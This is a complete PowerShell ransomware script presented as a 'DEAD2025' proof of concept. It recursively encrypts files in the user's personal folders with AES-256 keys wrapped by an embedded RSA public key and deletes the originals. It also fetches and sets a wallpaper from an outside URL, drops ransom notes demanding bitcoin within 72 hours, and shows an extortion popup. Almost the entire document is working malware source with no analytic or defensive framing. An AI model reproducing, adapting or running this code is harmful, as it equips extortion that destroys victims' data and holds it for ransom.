<#
.SYNOPSIS
    DEAD2025 Ransomware PoC - Hybrid Encryption (AES-256-CBC + RSA-2048-OAEP)
    Uses provided RSA key pair for secure key exchange.
    Features:
    - Per-file unique AES keys (RSA-encrypted)
    - Wallpaper change
    - Ransom note deployment
    - System modifications
#>

# === CONFIGURATION ===
$ErrorActionPreference = "SilentlyContinue"
$Extension = ".DEAD2025"  # Encrypted file extension
$VictimID = ([System.Guid]::NewGuid()).ToString().Substring(0, 8).ToUpper()
$BitcoinAddress = "bc1qyourbitcoinaddresshere1234567890"  # REPLACE
$Email = "recovery2025@proton.me"  # REPLACE

# === RSA PUBLIC KEY (From your provided key) ===
$PublicKeyXml = @"
<RSAKeyValue>
    <Modulus>
        Xy9QlqDKY55EI5tyyGr8wWsSmqAB6OzEEY5IABPiCLssGcYmMWphk2FKqVkEbuprzGbvOfgCiZIudKDEvYfzVnBNgd7HaYBm8up4aP8d/okkvcOGKsdsdDI0S8P+FZeLv0aUa5NGE9CgPQdLeY+PJ7g9E+pYteIiDcET7f77XNEAS0LGAAvxvFWCk90bWlcVVrTN7VOk9N5sP1orJVz6LBHK9Wp7WfyZe2y5UIBs/pbD+2Y2oRsKTiXy/jgv80Xd9vMEtI7YjhwobGPHue8KNLyYEz5uvK6I/+Gs0+DvxG6KTo4XZH6NtplysLcZpw5jDdlJUbDpoE6ua1r/JB+VYJjL+YPLdqgpV/HYNXUOfP0G7sxQuwMflK35P/a/XTbBXVp90i5DxuuxHmpIAex+t58sS2rQsBSTHQj7JtcS5iJEE5EgB2NFESEBWxN2zZBgwG32O1raC4+FimAE8klB9zkMcy5cuVvIZs8213uMDwHE5X7WuOXJ/mwJRYrwyvQ5/5Yz20ZlrYXNpikdmSwsSP65RXdqKCRXprLNg8E23n2pJ+c9+v3ZdAvsmxWx9bvt4LQzFjhw1e6h8yAsHQgANOMBI7zTc22jw5hP2x+5boiCMOIUlrobvw2t2702AR/A5aYoC50KLp3uP26Z5hCuixOOUvzRB6J4nc4MhV8CAwEAAQ==
    </Modulus>
    <Exponent>AQAB</Exponent>
</RSAKeyValue>
"@

# === WALLPAPER SETUP ===
$WallpaperUrl = "https://i.imgur.com/XYZ1234.jpg"  # REPLACE with direct image URL
$WallpaperPath = "$env:TEMP\dead2025_wallpaper.jpg"

try {
    Invoke-WebRequest -Uri $WallpaperUrl -OutFile $WallpaperPath -UseBasicParsing -ErrorAction Stop
    Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name WallPaper -Value $WallpaperPath -Force
    Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name WallpaperStyle -Value 10 -Force
    Set-ItemProperty -Path "HKCU:\Control Panel\Desktop" -Name TileWallpaper -Value 0 -Force
    rundll32.exe user32.dll, UpdatePerUserSystemParameters
} catch {
    Write-Warning "Wallpaper setup failed (using default)"
}

# === ENCRYPTION FUNCTIONS ===
# Load RSA public key
$rsa = [System.Security.Cryptography.RSACryptoServiceProvider]::new(2048)
$rsa.FromXmlString($PublicKeyXml)

# Target directories
$TargetDirs = @(
    "$env:USERPROFILE\Desktop",
    "$env:USERPROFILE\Documents",
    "$env:USERPROFILE\Downloads",
    "$env:USERPROFILE\Pictures",
    "$env:USERPROFILE\Music",
    "$env:USERPROFILE\Videos"
)

# Get all files to encrypt
$AllFiles = $TargetDirs | ForEach-Object {
    if (Test-Path $_) {
        Get-ChildItem -Path $_ -File -Recurse -ErrorAction SilentlyContinue | Where-Object {
            $_.Extension -notin @('.exe', '.dll', '.sys', '.lnk', '.ps1', '.encrypted', '.DEAD2025') -and
            $_.FullName -notmatch 'README_DECRYPT\.txt$'
        }
    }
}

# Encryption process
$EncryptedCount = 0
foreach ($File in $AllFiles) {
    try {
        # Generate AES key/IV
        $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.KeySize = 256
        $aes.GenerateKey()
        $aes.GenerateIV()

        # Read file
        $plaintext = [System.IO.File]::ReadAllBytes($File.FullName)

        # Encrypt with AES
        $encryptor = $aes.CreateEncryptor($aes.Key, $aes.IV)
        $ciphertext = $encryptor.TransformFinalBlock($plaintext, 0, $plaintext.Length)

        # Encrypt AES key with RSA
        $encryptedKey = $rsa.Encrypt($aes.Key, $true)  # OAEP padding

        # Build final blob: IV (16) + encrypted AES key + ciphertext
        $finalData = $aes.IV + $encryptedKey + $ciphertext

        # Save encrypted file
        $encryptedPath = $File.FullName + $Extension
        [System.IO.File]::WriteAllBytes($encryptedPath, $finalData)

        # Delete original
        Remove-Item -Path $File.FullName -Force -ErrorAction SilentlyContinue

        $EncryptedCount++
        Write-Host "[+] Encrypted: $($File.Name)" -ForegroundColor Green
    } catch {
        Write-Host "[-] Failed: $($File.Name)" -ForegroundColor Red
    }
}

# === RANSOM NOTE ===
$RansomNote = @"
╔══════════════════════════════════════════════════════════════╗
███████╗██████╗░░█████╗░██████╗░  ░█████╗░███╗░░██╗███████╗░█████╗░
██╔════╝██╔══██╗██╔══██╗██╔══██╗  ██╔══██╗████╗░██║██╔════╝██╔══██╗
█████╗░░██████╔╝███████║██████╔╝  ██║░░██║██╔██╗██║█████╗░░██║░░██║
██╔══╝░░██╔══██╗██╔══██║██╔══██╗  ██║░░██║██║╚████║██╔══╝░░██║░░██║
██║░░░░░██║░░██║██║░░██║██║░░██║  ╚█████╔╝██║░╚███║███████╗╚█████╔╝
╚═╝░░░░░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝  ░╚════╝░╚═╝░░╚══╝╚══════╝░╚════╝░

   YOUR FILES HAVE BEEN ENCRYPTED!
   -----------------------------
   Victim ID: $VictimID
   Files Encrypted: $EncryptedCount

   To restore your files:
   1. Send 0.5 BTC to: $BitcoinAddress
   2. Email your Victim ID + TXID to: $Email

   You have 72 hours.
   After that, your data will be permanently lost.

╚══════════════════════════════════════════════════════════════╝
"@

# Save ransom note to multiple locations
$RansomNote | Out-File -FilePath "$env:USERPROFILE\Desktop\README_DECRYPT.txt" -Encoding UTF8 -Force
$RansomNote | Out-File -FilePath "$env:USERPROFILE\Documents\README_DECRYPT.txt" -Encoding UTF8 -Force
$RansomNote | Out-File -FilePath "$env:PUBLIC\Desktop\README_DECRYPT.txt" -Encoding UTF8 -Force

# === FINAL POPUP ===
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.MessageBox]::Show(
    "ALL YOUR FILES HAVE BEEN ENCRYPTED!`n`nVictim ID: $VictimID`nSend 0.5 BTC to $BitcoinAddress`nThen email $Email`n`nYou have 72 hours.",
    "YOUR FILES ARE ENCRYPTED",
    [System.Windows.Forms.MessageBoxButtons]::OK,
    [System.Windows.Forms.MessageBoxIcon]::Error
)

# Open ransom note
Start-Process "$env:USERPROFILE\Desktop\README_DECRYPT.txt"